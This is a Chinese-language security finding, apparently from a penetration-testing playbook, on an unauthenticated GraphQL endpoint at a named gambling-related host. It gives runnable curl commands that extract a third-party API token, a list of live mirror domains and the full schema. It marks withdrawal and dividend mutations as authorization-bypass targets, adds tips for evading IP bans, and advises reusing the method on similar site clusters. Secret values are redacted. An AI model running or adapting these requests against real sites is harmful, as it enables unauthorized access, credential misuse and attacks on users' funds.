# 888.dsyule58.com /APIV2/GraphQL 未认证配置/域名清单泄露

## 定性
- 类别：info-expose（信息泄露 / 未授权访问）
- 严重度：High（泄露第三方计划单 API Token 与全量基础设施清单，且为 BFLA/资金接口验证提供完整 schema）
- 入口：`https://<HOST>/APIV2/GraphQL`（POST，`content-type: application/json`）
- 前置：端点可达即可，**无需登录、无需 Cookie/token**

## 指纹
- 响应头：`x-powered-by: PHP/5.6.40`、`server: nginx`、`access-control-allow-origin: *`、`whoami: Dachiyidun`（大池亿盾 CDN）
- 前端为 standalone SPA bundle（如 `/<assets>/standalone/index.html`），bundle 与 `/APIV2/GraphQL` 同源同接口

## 请求 1：Config（含凭据类信息）
```bash
curl -sk --noproxy '*' -H 'content-type: application/json' -X POST --data '{"query":"{ Config { platform_setting { plan_api_token plan_lottery_api_url plan_list_api_url plan_info_api_url } ios_download_url android_download_url pc_download_url service_live_link kline_trading_view_url web_socket_trading_view_url } }"}' https://<HOST>/APIV2/GraphQL
```
响应结构（敏感值已脱敏）：
```json
{"data":{"Config":{
  "platform_setting":{
    "plan_api_token":"<REDACTED>",
    "plan_lottery_api_url":"https://pubapi-v3.<plan-api-host>/v3/lotteries",
    "plan_list_api_url":"https://pubapi-v3.<plan-api-host>/v3/planList/planNameSet/1",
    "plan_info_api_url":"https://pubapi-v3.<plan-api-host>/v3/planInfo/format/kr"
  },
  "ios_download_url":"https://<mirror>/assets/standalone/index.html",
  "android_download_url":"https://<apk-short-link>",
  "pc_download_url":"https://<storage-host>/<path>/DSBooterx64.exe",
  "service_live_link":"https://<live-host>",
  "kline_trading_view_url":"https://standalone.<kline-host>/widgetembed",
  "web_socket_trading_view_url":"wss://li-hon.<kline-host>"
}}}
```
价值：第三方计划单 API Token 明文 + 计划单 API / 支付 / 下载分发 / K 线 / WSS 行情等外联基础设施清单。

## 请求 2：DomainListV2（在用镜像域名清单）
```bash
curl -sk --noproxy '*' -H 'content-type: application/json' -X POST --data '{"query":"{ DomainListV2(get_pass_sysconfig:true){ id domain_name domain_status location is_use_for_patch allow_websocket } }"}' https://<HOST>/APIV2/GraphQL
```
响应：数组，每条含 `id / domain_name / domain_status=DomainStatusUsing / location / is_use_for_patch=1 / allow_websocket`。
本目标返回 20 条，形如：
- `https://888.dsyule03|05|10|25|26|41|58|61|62|74.com`
- `https://666.dsyule1170|2320|3627|3780|6166|8062|8200|8533|9276|9304.com`

`get_pass_sysconfig:true` 是关键参数：不传很可能只返回当前域或空数组。

## 请求 3：schema 全量自省
```bash
# 类型总览
curl -sk --noproxy '*' -H 'content-type: application/json' -X POST \
  --data '{"query":"{__schema{queryType{name} mutationType{name} types{name kind}}}"}' https://<HOST>/APIV2/GraphQL

# Query 字段（本例 100 个）
curl -sk --noproxy '*' -H 'content-type: application/json' -X POST \
  --data '{"query":"{__type(name:\"Query\"){fields{name args{name type{name kind ofType{name kind}}}}}}"}' https://<HOST>/APIV2/GraphQL

# Mutation 字段（本例 183 个）
curl -sk --noproxy '*' -H 'content-type: application/json' -X POST \
  --data '{"query":"{__type(name:\"Mutation\"){fields{name args{name type{name kind ofType{name kind}}}}}}"}' https://<HOST>/APIV2/GraphQL
```
本目标：`__schema` 返回 977 个类型；`Query` 100 字段、`Mutation` 183 字段。
Mutation 中观察到资金/配置类：`ConfirmWithdraw`、`AddWithdrawOrder`、`BatchModifyUserSetting`、`ModifyUserDividendSetting` —— 全部列入 BFLA 候选，但**不要拿真实 id 试**，用不存在的 id 做无副作用探测。

## 判据与证伪
- 成立：HTTP 200，`data.Config` / `data.DomainListV2` 有真实业务值；`__schema.types` 数量级合理（数百）。
- 不成立：返回 `error_code 10004`「用户尚未登入」（该字段走鉴权，例如 `AdminPushLoginTokenInfo`），或 data 恒为 null。
- 假阴性来源：本地/平台代理拦截把响应替换成代理页 → 必须 `--noproxy '*'`；主站按出口 IP 封禁 → 改打 DomainListV2 里的任一镜像域名（同 bundle、同接口）。

## 影响
- 凭据类：第三方计划单 API Token 可直接用于对外 API 冒用/伪造计划单数据。
- 测绘类：20 个在用镜像域名 + 下载分发 / K 线 / WSS / 支付外联域名 → 镜像站横向入口、钓鱼与社工面。
- 攻击面：全量 schema 让 BFLA、注入、资金逻辑（提现确认、分红设置）验证从盲测变为定点。

## 复用建议
1. 同类 PHP 站群先探 `/APIV2/GraphQL`、`/graphql`、`/api/graphql` 三条路径，一条被判死不代表其余不可用。
2. 自省开着时**先拿 Mutation 列表再谈危害**，只读 query 措辞，mutation 一律用不存在 id。
3. 落盘/上报前把 `plan_api_token`、下载 token 等替换为 `<REDACTED>`。
